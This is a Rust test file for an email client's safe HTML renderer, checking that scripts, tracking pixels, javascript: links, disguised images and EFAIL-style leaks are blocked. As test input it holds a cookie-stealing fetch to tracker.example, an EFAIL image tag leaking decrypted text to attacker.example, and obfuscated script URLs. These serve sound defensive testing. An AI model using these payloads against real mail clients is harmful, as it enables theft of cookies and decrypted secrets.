use proptest::prelude::*;
use vietmail_core_types::{DisplayBlock, ErrorCode, ImageSource, ImageState, Inline, LimitKind};

use crate::*;

fn render(html: &str) -> Vec<DisplayBlock> {
    html_to_blocks(html, &[], &RenderOptions::default()).unwrap()
}

/// Nesting depth of a tree (a flat list of paragraphs is depth 1).
fn depth(blocks: &[DisplayBlock]) -> usize {
    blocks
        .iter()
        .map(|b| {
            1 + match b {
                DisplayBlock::Quote { blocks } => depth(blocks),
                DisplayBlock::List { items, .. } => items.iter().map(|i| depth(&i.blocks)).max().unwrap_or(0),
                DisplayBlock::Table { rows } => rows.iter().flatten().map(|c| depth(c)).max().unwrap_or(0),
                _ => 0,
            }
        })
        .max()
        .unwrap_or(0)
}

/// All visible text of a tree, for "does this string appear anywhere" checks.
fn dump(blocks: &[DisplayBlock]) -> String {
    format!("{blocks:?}")
}

fn png(w: u32, h: u32) -> Vec<u8> {
    let mut v = b"\x89PNG\r\n\x1A\n\x00\x00\x00\x0DIHDR".to_vec();
    v.extend_from_slice(&w.to_be_bytes());
    v.extend_from_slice(&h.to_be_bytes());
    v.extend_from_slice(&[8, 6, 0, 0, 0, 0, 0, 0, 0]);
    v
}

fn gif(w: u16, h: u16) -> Vec<u8> {
    let mut v = b"GIF89a".to_vec();
    v.extend_from_slice(&w.to_le_bytes());
    v.extend_from_slice(&h.to_le_bytes());
    v.extend_from_slice(&[0, 0, 0]);
    v
}

fn jpeg(w: u16, h: u16) -> Vec<u8> {
    let mut v = vec![0xFF, 0xD8, 0xFF, 0xC0, 0x00, 0x11, 0x08];
    v.extend_from_slice(&h.to_be_bytes());
    v.extend_from_slice(&w.to_be_bytes());
    v.extend_from_slice(&[0x03, 0x01, 0x22, 0x00, 0x02, 0x11, 0x01, 0x03, 0x11, 0x01, 0xFF, 0xD9]);
    v
}

// --- email-messaging › Safe HTML Rendering: script and remote tracking images ---

#[test]
fn script_css_urls_and_tracking_pixels_are_neutralised() {
    let html = r#"<html><head><style>body{background-image:url(https://tracker.example/bg.png)}</style>
        <link rel="stylesheet" href="https://tracker.example/x.css">
        <script>fetch('https://tracker.example/steal?c='+document.cookie)</script></head>
        <body style="background-image: url(https://tracker.example/bg.png)">
        <p>Xin chào <b>anh</b>,</p>
        <img src="https://tracker.example/pixel.png" width="1" height="1">
        <script>alert(1)</script><svg onload="alert(2)"><image href="https://tracker.example/svg.png"/></svg>
        </body></html>"#;
    let blocks = render(html);
    let text = dump(&blocks);
    for leaked in ["alert", "fetch", "cookie", "bg.png", "x.css", "svg.png", "background"] {
        assert!(!text.contains(leaked), "{leaked} leaked: {text}");
    }
    assert!(text.contains("Xin chào") && text.contains("anh"));
    // Remote image: a blocked placeholder only, with the option to load it manually.
    assert_eq!(
        images(&blocks),
        vec![(&ImageSource::Remote { url: "https://tracker.example/pixel.png".into() }, ImageState::Blocked)]
    );
}

#[test]
fn remote_images_load_only_after_the_user_allows_them() {
    let html = r#"<img src="https://cdn.example/a.png"><img src="//cdn.example/b.png">"#;
    let allowed = RenderOptions { allow_remote_images: true, ..RenderOptions::default() };
    let blocks = html_to_blocks(html, &[], &allowed).unwrap();
    let states: Vec<_> = images(&blocks).into_iter().map(|(_, s)| s).collect();
    assert_eq!(states, vec![ImageState::RemoteAllowed, ImageState::RemoteAllowed]);
    assert!(dump(&blocks).contains("https://cdn.example/b.png"));
}

#[test]
fn script_urls_never_become_links_or_images() {
    let blocks = render(
        r#"<a href="java&#x09;script:alert(1)">Bấm vào đây</a> <a href=" https://ok.example/ ">OK</a>
           <img src="javascript:alert(1)" alt="ảnh"><img src="data:image/png;base64,AAAA">"#,
    );
    let text = dump(&blocks);
    assert!(!text.contains("javascript") && !text.contains("data:"));
    assert!(text.contains("Bấm vào đây") && text.contains("ảnh"));
    let DisplayBlock::Paragraph { inlines } = &blocks[0] else { panic!("{blocks:?}") };
    assert!(inlines.contains(&Inline::Link { text: "OK".into(), href: "https://ok.example/".into() }));
    assert!(images(&blocks).is_empty());
}

// --- email-messaging › Safe HTML Rendering: CID images and limits ---

#[test]
fn valid_cid_images_are_decoded() {
    let (p, g, j) = (png(64, 64), gif(10, 10), jpeg(4096, 4096));
    let parts = [
        InlineImage { content_id: "<logo@example>", bytes: &p },
        InlineImage { content_id: "anim@example", bytes: &g },
        InlineImage { content_id: "<photo@example>", bytes: &j },
    ];
    let html = r#"<img src="cid:logo@example"><img src="CID:anim%40example"><img src="cid:photo@example">"#;
    let blocks = html_to_blocks(html, &parts, &RenderOptions::default()).unwrap();
    let got: Vec<_> = images(&blocks).into_iter().map(|(_, s)| s).collect();
    assert_eq!(got, vec![ImageState::Decoded; 3]);
}

#[test]
fn svg_bad_magic_and_oversize_images_are_rejected() {
    let svg = b"<svg xmlns='http://www.w3.org/2000/svg' onload='alert(1)'/>".to_vec();
    let exe = b"MZ\x90\x00 pretending to be a PNG".to_vec();
    let wide = png(4097, 10);
    let mut huge = png(100, 100);
    huge.resize(MAX_IMAGE_BYTES + 1, 0);
    let parts = [
        InlineImage { content_id: "svg", bytes: &svg },
        InlineImage { content_id: "exe", bytes: &exe },
        InlineImage { content_id: "wide", bytes: &wide },
        InlineImage { content_id: "huge", bytes: &huge },
    ];
    let html =
        r#"<img src="cid:svg"><img src="cid:exe"><img src="cid:wide"><img src="cid:huge"><img src="cid:missing">"#;
    let blocks = html_to_blocks(html, &parts, &RenderOptions::default()).unwrap();
    let got: Vec<_> = images(&blocks).into_iter().map(|(_, s)| s).collect();
    assert_eq!(got, vec![ImageState::Rejected; 5]);
    assert_eq!(inline_image_state(&png(4096, 1)), ImageState::Decoded);
    assert_eq!(inline_image_state(&png(0, 1)), ImageState::Rejected);
}

#[test]
fn html_over_two_mebibytes_is_refused() {
    let big = format!("<p>{}</p>", "a".repeat(MAX_HTML_BYTES));
    assert_eq!(
        html_to_blocks(&big, &[], &RenderOptions::default()),
        Err(ErrorCode::LimitExceeded { limit: LimitKind::HtmlSize })
    );
    let just_fits = "a".repeat(MAX_HTML_BYTES);
    assert!(html_to_blocks(&just_fits, &[], &RenderOptions::default()).is_ok());
}

#[test]
fn deep_nesting_is_capped_at_32_levels_without_losing_text() {
    let quotes = format!("{}tận cùng{}", "<blockquote>".repeat(10_000), "</blockquote>".repeat(10_000));
    let blocks = render(&quotes);
    assert!(depth(&blocks) <= MAX_DEPTH, "depth {}", depth(&blocks));
    assert!(dump(&blocks).contains("tận cùng"));

    let mixed = format!("{}x", "<ul><li><table><tr><td><div><b>".repeat(5_000));
    let blocks = render(&mixed);
    assert!(depth(&blocks) <= MAX_DEPTH);
    assert!(dump(&blocks).contains('x'));
}

// --- spam-phishing-defense › Junk: images isolated at the client ---

#[test]
fn junk_mail_blocks_remote_and_inline_images_and_thumbnails() {
    let p = png(16, 16);
    let parts = [InlineImage { content_id: "logo", bytes: &p }];
    let junk = RenderOptions { in_junk: true, allow_remote_images: true, ..RenderOptions::default() };
    let blocks =
        html_to_blocks(r#"<img src="https://spam.example/p.gif"><img src="cid:logo">"#, &parts, &junk).unwrap();
    let got: Vec<_> = images(&blocks).into_iter().map(|(_, s)| s).collect();
    assert_eq!(got, vec![ImageState::Blocked, ImageState::Blocked]);
    assert!(!junk.remote_images_allowed());
    assert!(!junk.attachment_thumbnails_allowed());
    assert!(RenderOptions::default().attachment_thumbnails_allowed());
}

// --- email-encryption › EFAIL: decrypted parts isolated, no remote content ---

#[test]
fn efail_parts_are_isolated_and_remote_content_blocked() {
    let allowed = RenderOptions { allow_remote_images: true, ..RenderOptions::default() };
    let parts = [
        MessagePart { body: PartBody::Html(r#"<img src="https://attacker.example/?x="#), decrypted: false },
        MessagePart { body: PartBody::Html("<p>SECRET hợp đồng</p>"), decrypted: true },
        MessagePart { body: PartBody::Html(r#"">"#), decrypted: false },
        MessagePart { body: PartBody::Html(r#"<img src="https://cdn.example/logo.png">"#), decrypted: false },
    ];
    let blocks = render_message(&parts, &[], &allowed).unwrap();
    for (source, state) in images(&blocks) {
        assert_eq!(state, ImageState::Blocked);
        if let ImageSource::Remote { url } = source {
            assert!(!url.contains("SECRET"), "{url}");
        }
    }
    assert!(dump(&blocks).contains("SECRET hợp đồng"));
    let boundaries: Vec<_> = blocks
        .iter()
        .filter_map(|b| match b {
            DisplayBlock::PartBoundary { part_index, decrypted } => Some((*part_index, *decrypted)),
            _ => None,
        })
        .collect();
    assert_eq!(boundaries, vec![(0, false), (1, true), (2, false), (3, false)]);
}

#[test]
fn a_single_clear_part_has_no_boundary() {
    let parts = [MessagePart { body: PartBody::Text("Chào bạn\nDòng 2\n\nĐoạn 2"), decrypted: false }];
    let blocks = render_message(&parts, &[], &RenderOptions::default()).unwrap();
    assert_eq!(blocks.len(), 2);
    assert!(matches!(&blocks[0], DisplayBlock::Paragraph { inlines } if inlines.len() == 3));
}

// --- structure ---

#[test]
fn structure_headings_lists_quotes_tables_pre() {
    let blocks = render(
        "<h2>Tiêu   đề</h2><ol><li>Một<li>Hai</ol><blockquote><p>Trích dẫn</p></blockquote>\
         <table><tr><td>A</td><td>B</td></tr><tr><td>C</td></tr></table><pre>\n  x  y\n</pre><hr>",
    );
    assert!(matches!(&blocks[0], DisplayBlock::Heading { level: 2, inlines } if dump_inlines(inlines) == "Tiêu đề"));
    assert!(matches!(&blocks[1], DisplayBlock::List { ordered: true, items } if items.len() == 2));
    assert!(matches!(&blocks[2], DisplayBlock::Quote { blocks } if blocks.len() == 1));
    assert!(matches!(&blocks[3], DisplayBlock::Table { rows } if rows.len() == 2 && rows[0].len() == 2));
    assert_eq!(blocks[4], DisplayBlock::Preformatted { text: "  x  y\n".into() });
    assert_eq!(blocks[5], DisplayBlock::Rule);
}

fn dump_inlines(inlines: &[Inline]) -> String {
    inlines
        .iter()
        .map(|i| match i {
            Inline::Text { text, .. } | Inline::Link { text, .. } => text.clone(),
            _ => "\n".into(),
        })
        .collect()
}

#[test]
fn whitespace_collapses_around_links_and_styles() {
    let blocks = render("<p>  Vui lòng   <a href='https://x.example'> xem\n tại   đây </a>  ngay. <i>Cảm ơn</i></p>");
    let DisplayBlock::Paragraph { inlines } = &blocks[0] else { panic!("{blocks:?}") };
    assert_eq!(dump_inlines(inlines), "Vui lòng xem tại đây ngay. Cảm ơn");
    assert!(inlines.iter().any(|i| matches!(i, Inline::Text { style, .. } if style.italic)));
}

proptest! {
    #![proptest_config(ProptestConfig::with_cases(256))]

    #[test]
    fn arbitrary_input_never_panics_and_stays_shallow(s in any::<String>()) {
        let blocks = render(&s);
        prop_assert!(depth(&blocks) <= MAX_DEPTH);
    }

    #[test]
    fn tag_soup_never_panics_and_stays_shallow(
        tags in proptest::collection::vec(
            prop::sample::select(vec![
                "<ul>", "</ul>", "<li>", "<table>", "<tr>", "<td>", "</td>", "</table>", "<blockquote>",
                "</blockquote>", "<pre>", "</pre>", "<a href='https://e.example'>", "</a>", "<b>", "<h1>",
                "</h1>", "<script>", "</script>", "<svg>", "</svg>", "<img src='cid:x'>", "<br>", "text ", "<p>",
            ]),
            0..400,
        )
    ) {
        let blocks = render(&tags.concat());
        prop_assert!(depth(&blocks) <= MAX_DEPTH);
    }
}

#[test]
fn plain_text_of_html_only_body_keeps_visible_text_only() {
    let text = extract_plain_text(
        "<html><head><style>p{color:red}</style><script>alert('x')</script></head><body>\
         <h1>Đơn hàng tháng 12</h1><p>Địa điểm giao tại <b>Đà&nbsp;Nẵng</b></p>\
         <ul><li>Mục <a href='https://x.example/secret'>một</a></li></ul>\
         <table><tr><td>ô A</td><td>ô B</td></tr></table><img src='https://t.example/p.png' alt='logo'></body></html>",
    );
    for expected in ["Đơn hàng tháng 12", "Địa điểm giao tại Đà\u{a0}Nẵng", "Mục một", "ô A", "ô B", "logo"] {
        assert!(text.contains(expected), "{expected:?} missing in {text:?}");
    }
    for hidden in ["color:red", "alert", "x.example", "t.example"] {
        assert!(!text.contains(hidden), "{hidden:?} leaked into {text:?}");
    }
}

#[test]
fn plain_text_of_oversized_html_is_cut_not_refused() {
    let mut html = String::from("<p>đầu thư</p>");
    while html.len() <= MAX_HTML_BYTES {
        html.push_str("<p>ừ</p>");
    }
    let text = extract_plain_text(&html);
    assert!(text.starts_with("đầu thư"));
    assert!(text.len() < MAX_HTML_BYTES);
}

proptest! {
    #![proptest_config(ProptestConfig::with_cases(256))]

    #[test]
    fn plain_text_never_panics_on_arbitrary_input(s in any::<String>()) {
        let _ = extract_plain_text(&s);
    }
}
